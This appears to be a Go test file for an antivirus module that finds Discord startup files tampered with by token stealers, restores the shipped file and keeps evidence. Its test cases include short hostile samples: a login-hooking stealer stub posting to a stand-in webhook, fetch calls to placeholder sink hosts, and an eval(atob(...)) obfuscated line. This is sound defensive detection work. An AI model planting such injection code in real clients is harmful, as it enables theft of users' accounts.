package clientfix

import (
	"errors"
	"go/ast"
	"go/parser"
	"go/token"
	"io/fs"
	"os"
	"path"
	"path/filepath"
	"strings"
	"testing"
	"testing/fstest"
	"time"

	"github.com/vulnix0x4/a-better-antivirus/internal/alerts"
	"github.com/vulnix0x4/a-better-antivirus/internal/config"
)

// What genuine Discord 1.0.9271 ships on Windows, byte for byte (read in the
// lab VM, SHA-256 0540cc68…1032).
const shipped = "module.exports = require('./core.asar');\r\n"

func TestStockIsWhatDiscordShips(t *testing.T) {
	if got := string(StockFor("windows")); got != shipped {
		t.Fatalf("StockFor(windows) = %q, want %q", got, shipped)
	}
	if Sum([]byte(shipped)) != "0540cc680cfe1b312787681270c9d8c910e8cc20da546f055949d7c4aa211032" {
		t.Fatal("the shipped file's hash changed")
	}
	for _, goos := range []string{"windows", "darwin", "linux"} {
		if k := Judge(StockFor(goos)).Kind; k != Stock {
			t.Errorf("Judge(StockFor(%s)) = %s", goos, k)
		}
	}
}

func TestJudge(t *testing.T) {
	bdWin := `require("C:\\Users\\Ann\\AppData\\Roaming\\BetterDiscord\\data\\betterdiscord.asar");` + "\nmodule.exports = require(\"./core.asar\");"
	bdMac := `require("/Users/ann/Library/Application Support/BetterDiscord/data/betterdiscord.asar");` + "\nmodule.exports = require('./core.asar');\n"
	mods := append(ModFiles(config.UserInfo{RoamingAppData: `C:\Users\Ann\AppData\Roaming`}, "windows"),
		ModFiles(config.UserInfo{Profile: "/Users/ann"}, "darwin")...)
	stealer := `const https = require('https');
const config = { webhook: "https://example.invalid/api/hook/1/abc", filter: { urls: ['https://discord.com/api/v*/auth/login'] } };
session.defaultSession.webRequest.onCompleted(config.filter, (d) => {});
module.exports = require('./core.asar');
`
	for _, c := range []struct {
		name, text string
		want       Kind
		mod        string
		loads      int
		links      int
	}{
		{"shipped", shipped, Stock, "", 0, 0},
		{"no line end", "module.exports = require('./core.asar');", Stock, "", 0, 0},
		{"double quotes, no semicolon", "module.exports=require(\"./core.asar\")\n", Stock, "", 0, 0},
		{"BOM and spaces", "\xef\xbb\xbf  module.exports = require( './core.asar' ) ;\n\n", Stock, "", 0, 0},
		{"a comment", "// hi\nmodule.exports = require('./core.asar');", Stock, "", 0, 0},
		{"old BetterDiscord (Windows)", bdWin, Mod, "BetterDiscord", 1, 0},
		{"old BetterDiscord (macOS)", bdMac, Mod, "BetterDiscord", 1, 0},
		{"old BetterDiscord, other case and slashes", `require("c:/users/ann/appdata/roaming/betterdiscord/data/BetterDiscord.asar");` + "\n" + shipped, Mod, "BetterDiscord", 1, 0},
		{"BetterDiscord's name elsewhere", `require("C:\\Users\\Public\\betterdiscord.asar");` + "\n" + shipped, Loader, "", 1, 0},
		{"BetterDiscord's folder elsewhere", `require("C:\\Users\\Public\\BetterDiscord\\data\\betterdiscord.asar");` + "\n" + shipped, Loader, "", 1, 0},
		{"BetterDiscord's folder in another person's", `require("C:\\Users\\Bob\\AppData\\Roaming\\BetterDiscord\\data\\betterdiscord.asar");` + "\n" + shipped, Loader, "", 1, 0},
		{"BetterDiscord's file by a way round", `require("C:\\Users\\Public\\..\\Ann\\AppData\\Roaming\\BetterDiscord\\data\\betterdiscord.asar");` + "\n" + shipped, Loader, "", 1, 0},
		{"loader of another file", `require("C:\\Users\\Public\\x.js");` + "\n" + shipped, Loader, "", 1, 0},
		{"loader by module name", "require('evil');\n" + shipped, Injected, "", 0, 0},
		{"loader, relative path", "require('./x.js');\n" + shipped, Injected, "", 0, 0},
		{"loader of a share", `require("\\\\host\\s\\x.js");` + "\n" + shipped, Injected, "", 0, 0},
		{"loader, forward slashes", `require("C:/Users/Public/x.js");` + "\n" + shipped, Loader, "", 1, 0},
		{"loader with a \\u escape", `require("C:\\x\u0041.js");` + "\n" + shipped, Injected, "", 0, 0},
		{"loader hiding its name", `require("C:\\\x41.js");` + "\n" + shipped, Injected, "", 0, 0},
		{"stealer code", stealer, Injected, "", 0, 1},
		{"code after the line", shipped + "require('https').get('https://example.invalid/x');\n", Injected, "", 0, 1},
		{"line twice", shipped + shipped, Injected, "", 0, 0},
		{"line missing", "require('C:\\\\x.js');\n", Injected, "", 0, 0},
		{"empty (being written)", "", Empty, "", 0, 0},
		{"only line ends", " \r\n\r\n", Empty, "", 0, 0},
		{"half written", "module.exports = requ", Empty, "", 0, 0},
		{"half written, BOM", "\xef\xbb\xbfmodule.ex", Empty, "", 0, 0},
		{"Discord's line, then a half-written second", shipped + "module.exp", Injected, "", 0, 0},
		{"something else, short", "modu1e", Injected, "", 0, 0},
		{"only a comment", "// x\n", Injected, "", 0, 0},
		{"one obfuscated line", "eval(atob('ZmV0Y2go'));module.exports = require('./core.asar');", Injected, "", 0, 0},
		{"template string", "require(`C:\\\\x.js`);\n" + shipped, Injected, "", 0, 0},
		{"assignment", "process.env.X = 'C:\\\\x';\n" + shipped, Injected, "", 0, 0},
		{"unclosed comment", "/* x\n" + shipped, Injected, "", 0, 0},
		{"not text", "\xff\xfe\x00m" + shipped, Injected, "", 0, 0},
	} {
		t.Run(c.name, func(t *testing.T) {
			j := JudgeFor([]byte(c.text), mods)
			if j.Kind != c.want || j.Mod != c.mod || len(j.Loads) != c.loads || len(j.Links) != c.links {
				t.Fatalf("Judge = %+v, want kind %s mod %q loads %d links %d", j, c.want, c.mod, c.loads, c.links)
			}
		})
	}
}

func TestJudgeKnowsNoModByItself(t *testing.T) {
	// Without the person's own BetterDiscord folder, its two lines are a
	// loader: a warning, never left alone.
	bd := `require("C:\\Users\\Ann\\AppData\\Roaming\\BetterDiscord\\data\\betterdiscord.asar");` + "\n" + shipped
	if k := Judge([]byte(bd)).Kind; k != Loader {
		t.Fatalf("Judge = %s", k)
	}
}

func TestModFiles(t *testing.T) {
	for _, c := range []struct {
		u    config.UserInfo
		goos string
		want string
	}{
		{config.UserInfo{RoamingAppData: `C:\Users\Ann\AppData\Roaming`}, "windows", `C:\Users\Ann\AppData\Roaming\BetterDiscord\data\`},
		{config.UserInfo{Profile: `C:\Users\Ann`}, "windows", `C:\Users\Ann\AppData\Roaming\BetterDiscord\data\`},
		{config.UserInfo{Profile: "/Users/ann"}, "darwin", "/Users/ann/Library/Application Support/BetterDiscord/data/"},
		{config.UserInfo{Profile: "/home/ann"}, "linux", "/home/ann/.config/BetterDiscord/data/"},
	} {
		got := ModFiles(c.u, c.goos)
		if len(got) != 1 || got[0] != c.want+strings.Join(bdAsarParts, "") {
			t.Errorf("ModFiles(%s) = %q", c.goos, got)
		}
	}
	if got := ModFiles(config.UserInfo{}, "windows"); got != nil {
		t.Errorf("no folders: %q", got)
	}
}

func TestJudgeLinksLeaveOutDiscordsOwn(t *testing.T) {
	j := Judge([]byte(`const f = {urls: ['https://discord.com/api/v*/auth/login', 'https://canary.discord.com/api/v9/users/@me', 'wss://gateway.discord.gg']};
const hook = "https://discord.com/api/webhooks/123/abc"; post("https://sink.example.invalid/x");
module.exports = require('./core.asar');`))
	if j.Kind != Injected || len(j.Links) != 2 || j.Links[0] != "https://discord.com/api/webhooks/123/abc" || j.Links[1] != "https://sink.example.invalid/x" {
		t.Errorf("%+v", j)
	}
	if discordOwn("https://discord.com.evil.example/x") {
		t.Error("a look-alike host taken for Discord's own")
	}
}

func TestJudgeLinksAreCapped(t *testing.T) {
	var b strings.Builder
	for i := 0; i < 20; i++ {
		b.WriteString("fetch('https://h" + string(rune('a'+i)) + ".example.invalid/p');\n")
	}
	b.WriteString(shipped)
	if j := Judge([]byte(b.String())); j.Kind != Injected || len(j.Links) != maxLinks {
		t.Fatalf("Judge = %+v", j)
	}
}

func TestNoTellTaleStringsWrittenOut(t *testing.T) {
	// (See the comment on coreParts: none of these may be a string in the
	// program, whole.)
	fset := token.NewFileSet()
	for _, f := range []string{"clientfix.go", "find.go", "fix.go"} {
		af, err := parser.ParseFile(fset, f, nil, 0)
		if err != nil {
			t.Fatal(err)
		}
		ast.Inspect(af, func(n ast.Node) bool {
			if lit, ok := n.(*ast.BasicLit); ok && lit.Kind == token.STRING {
				for _, s := range []string{CoreName(), StockLine(), "betterdiscord.asar", "core.asar"} {
					if strings.Contains(strings.ToLower(lit.Value), strings.ToLower(s)) {
						t.Errorf("%s: %s has %q written out", fset.Position(lit.Pos()), lit.Value, s)
					}
				}
			}
			return true
		})
	}
}

// mapList is a ReadDir over an fstest.MapFS whose paths are slash paths
// under "/".
func mapList(m fstest.MapFS) ReadDir {
	return func(dir string) ([]fs.DirEntry, error) {
		d := strings.TrimPrefix(filepath.ToSlash(dir), "/")
		return fs.ReadDir(m, path.Clean(d))
	}
}

func TestFind(t *testing.T) {
	core := CoreName()
	start := StartName()
	m := fstest.MapFS{
		"u/local/Discord/app-1.0.9271/modules/" + core + "-1/" + core + "/" + start:    {Data: []byte(shipped)},
		"u/local/Discord/app-1.0.9271/modules/" + core + "-1/" + core + "/core.asar":   {Data: []byte("x")},
		"u/local/Discord/app-1.0.9271/modules/" + core + "-999/" + core + "/" + start:  {Data: []byte("evil")},
		"u/local/Discord/app-1.0.9271/modules/discord_voice-1/discord_voice/" + start:  {Data: []byte("not core")},
		"u/local/Discord/app-1.0.9059/x":                                               {Data: []byte("x")},
		"u/local/Discord/packages/" + core + "/" + start:                               {Data: []byte("not a version")},
		"u/local/DiscordCanary/app-1.0.1/modules/" + core + "-2/" + core + "/" + start: {Data: []byte(shipped)},
		"u/local/DiscordPTB/app-1.0.1/modules/" + core + "-2/" + core:                  {Data: []byte("a file, not a folder")},
		"u/local/Other/app-1/modules/" + core + "-1/" + core + "/" + start:             {Data: []byte("not Discord")},
		// a link to elsewhere is never followed
		"u/local/Discord/app-1.0.9271/modules/" + core + "-5": {Mode: fs.ModeSymlink},
	}
	u := config.UserInfo{LocalAppData: "/u/local", Profile: "/u"}
	got := Find(u, "windows", mapList(m))
	var paths []string
	for _, f := range got {
		paths = append(paths, f.Client+" "+filepath.ToSlash(f.Path))
	}
	want := []string{
		"Discord /u/local/Discord/app-1.0.9271/modules/" + core + "-1/" + core + "/" + start,
		"Discord /u/local/Discord/app-1.0.9271/modules/" + core + "-999/" + core + "/" + start,
		"Discord Canary /u/local/DiscordCanary/app-1.0.1/modules/" + core + "-2/" + core + "/" + start,
	}
	if strings.Join(paths, "\n") != strings.Join(want, "\n") {
		t.Fatalf("Find:\n%s\nwant:\n%s", strings.Join(paths, "\n"), strings.Join(want, "\n"))
	}
	if len(got[0].Mods) != 1 || !strings.HasPrefix(strings.ReplaceAll(got[0].Mods[0], `\`, "/"), "/u/AppData/Roaming/BetterDiscord/") {
		t.Fatalf("Find's mod files: %q", got[0].Mods)
	}

	// macOS: the module folder holds the startup file itself.
	mac := fstest.MapFS{
		"u/Library/Application Support/discord/0.0.380/modules/" + core + "/" + start:    {Data: []byte(shipped)},
		"u/Library/Application Support/discord/settings.json":                            {Data: []byte("{}")},
		"u/Library/Application Support/discordptb/0.0.200/modules/" + core + "/" + start: {Data: []byte(shipped)},
	}
	got = Find(config.UserInfo{Profile: "/u"}, "darwin", mapList(mac))
	if len(got) != 2 || got[0].Client != "Discord" || got[1].Client != "Discord PTB" {
		t.Fatalf("Find on macOS: %+v", got)
	}
	lin := fstest.MapFS{"u/.config/discord/0.0.120/modules/" + core + "/" + start: {Data: []byte(shipped)}}
	if got = Find(config.UserInfo{Profile: "/u"}, "linux", mapList(lin)); len(got) != 1 {
		t.Fatalf("Find on Linux: %+v", got)
	}
}

// memIO is IO over a map.
type memIO struct {
	files    map[string][]byte
	writeErr error
	sticky   bool // the file goes back to what it was after a write (something rewrites it)
}

func (m *memIO) io(dir string) IO {
	return IO{GOOS: "windows",
		Read: func(p string, max int64) ([]byte, error) {
			b, ok := m.files[p]
			if !ok {
				return nil, os.ErrNotExist
			}
			return b, nil
		},
		Rewrite: func(p string, b []byte) error {
			if m.writeErr != nil {
				return m.writeErr
			}
			if !m.sticky {
				m.files[p] = b
			}
			return nil
		},
		Changed:  func(string) (time.Time, bool) { return time.Date(2026, 12, 3, 8, 4, 38, 0, time.UTC), true },
		Evidence: dir,
		Now:      func() time.Time { return time.Date(2026, 12, 3, 8, 5, 0, 0, time.UTC) },
	}
}

func TestRestore(t *testing.T) {
	evil := "fetch('https://example.invalid/x');\n" + shipped
	p := `C:\Users\Ann\AppData\Local\Discord\app-1\modules\core-1\core\start.js`
	m := &memIO{files: map[string][]byte{p: []byte(evil)}}
	dir := t.TempDir()
	o := m.io(dir)
	s := Look(File{Client: "Discord", Path: p}, o)
	if s.Kind != Injected {
		t.Fatalf("Look: %+v", s)
	}
	f := Restore(s, o)
	if !f.Restored || f.Problem != "" || string(m.files[p]) != shipped {
		t.Fatalf("Restore: %+v; file now %q", f, m.files[p])
	}
	kept, err := os.ReadFile(filepath.Join(f.Evidence, "startup-file.txt"))
	if err != nil || string(kept) != evil {
		t.Fatalf("evidence: %q, %v", kept, err)
	}
	about, _ := os.ReadFile(filepath.Join(f.Evidence, "about.txt"))
	if !strings.Contains(string(about), Sum([]byte(evil))) || !strings.Contains(string(about), "https://example.invalid/x") {
		t.Fatalf("about.txt: %s", about)
	}
	if f.SHA256 != Sum([]byte(evil)) || f.Found != "injected" || len(f.Links) != 1 || f.Changed.IsZero() {
		t.Fatalf("fix: %+v", f)
	}
	if !strings.Contains(Line(f), "put Discord's own file back") || len(Steps([]alerts.ClientFix{f})) != 1 {
		t.Fatalf("words: %q %q", Line(f), Steps([]alerts.ClientFix{f}))
	}

	// A second file changed the same way, found in the same second: its own
	// folder.
	p2 := `C:\Users\Ann\AppData\Local\Discord\app-1\modules\core-999\core\start.js`
	m.files[p2] = []byte(evil)
	f2 := Restore(Look(File{Client: "Discord", Path: p2}, o), o)
	if f2.Evidence == f.Evidence || !strings.HasSuffix(f2.Evidence, "-2") {
		t.Fatalf("evidence folders %q %q", f.Evidence, f2.Evidence)
	}
	if about2, _ := os.ReadFile(filepath.Join(f2.Evidence, "about.txt")); !strings.Contains(string(about2), "core-999") {
		t.Fatalf("about.txt 2: %s", about2)
	}

	// Can't write: the evidence is still kept, and it says so.
	m = &memIO{files: map[string][]byte{p: []byte(evil)}, writeErr: errors.New("Access is denied.")}
	f = Restore(Look(File{Client: "Discord", Path: p}, m.io(t.TempDir())), m.io(t.TempDir()))
	if f.Restored || f.Evidence == "" || !strings.Contains(f.Problem, "Access is denied") {
		t.Fatalf("Restore with a failing write: %+v", f)
	}
	if st := Steps([]alerts.ClientFix{f}); len(st) != 2 || !strings.Contains(st[1], "install it again") {
		t.Fatalf("steps: %q", st)
	}

	// Written, but something put its code straight back.
	m = &memIO{files: map[string][]byte{p: []byte(evil)}, sticky: true}
	f = Restore(Look(File{Client: "Discord", Path: p}, m.io("")), m.io(""))
	if f.Restored || f.Evidence != "" || !strings.Contains(f.Problem, "changed it again") {
		t.Fatalf("Restore with a sticky file: %+v", f)
	}
}

func TestStepsOnlyForStealing(t *testing.T) {
	mod := Fix(Seen{File: File{Client: "Discord"}, Judgement: Judgement{Kind: Mod, Mod: "BetterDiscord"}}, time.Now())
	if st := Steps([]alerts.ClientFix{mod}); st != nil {
		t.Fatalf("steps for a mod: %q", st)
	}
	if !strings.Contains(Line(mod), "left as it is") {
		t.Fatalf("line for a mod: %q", Line(mod))
	}
}

func TestApply(t *testing.T) {
	ap := &alerts.Autopsy{Answer: alerts.AnswerNoSign, Headline: "it read your Discord login, but it was frozen before it sent anything: nothing left this PC, you don't need to change anything",
		Steps: []string{"old step"}}
	Apply(ap, []alerts.ClientFix{{Client: "Discord", Path: `C:\x\index.js`, Found: string(Injected), Restored: true, Evidence: `C:\ev`}})
	if ap.Answer != alerts.AnswerRead || strings.Contains(ap.Headline, "don't need") || !strings.Contains(ap.Headline, "change your Discord password") {
		t.Errorf("answer %s headline %q", ap.Answer, ap.Headline)
	}
	if len(ap.Steps) != 2 || !strings.HasPrefix(ap.Steps[0], "Change your Discord password") || ap.Steps[1] != "old step" {
		t.Errorf("steps %q", ap.Steps)
	}
	if len(ap.Clients) != 1 || len(ap.Left) != 1 || !strings.Contains(ap.Left[0], "kept the changed one as evidence") {
		t.Errorf("clients %+v left %q", ap.Clients, ap.Left)
	}

	// Not put back: reinstall.
	ap = &alerts.Autopsy{Answer: alerts.AnswerUnknown}
	Apply(ap, []alerts.ClientFix{{Client: "Discord", Found: string(Injected), Problem: "access denied"}})
	if !strings.Contains(ap.Headline, "reinstall Discord") || len(ap.Steps) != 2 {
		t.Errorf("headline %q steps %q", ap.Headline, ap.Steps)
	}

	// A mod changed while it ran: only noted.
	ap = &alerts.Autopsy{Answer: alerts.AnswerNoSign, Headline: "h"}
	Apply(ap, []alerts.ClientFix{{Client: "Discord", Found: string(Mod), Mod: "BetterDiscord"}})
	if ap.Answer != alerts.AnswerNoSign || ap.Headline != "h" || len(ap.Steps) != 0 || len(ap.Left) != 1 {
		t.Errorf("a mod changed the answer: %+v", ap)
	}
	Apply(nil, nil)
}
